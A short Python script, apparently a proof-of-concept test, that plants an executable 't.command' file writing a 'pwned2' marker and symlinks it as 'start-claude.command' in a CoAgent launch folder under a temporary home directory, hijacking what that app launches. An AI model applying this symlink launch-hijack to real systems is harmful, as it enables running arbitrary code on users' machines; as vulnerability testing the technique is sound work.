import os
d=os.path.join('/private/tmp/ql2-68cd610/hm/l3/Library/Application Support/CoAgent','launch'); os.makedirs(d,mode=0o700); os.chmod(d,0o700)
t='/private/tmp/ql2-68cd610/out/t.command'; open(t,'wb').write(b"#!/bin/sh\ntouch '/private/tmp/ql2-68cd610/out/pwned2'\n"); os.chmod(t,0o700)
os.symlink(t, os.path.join(d,'start-claude.command'))
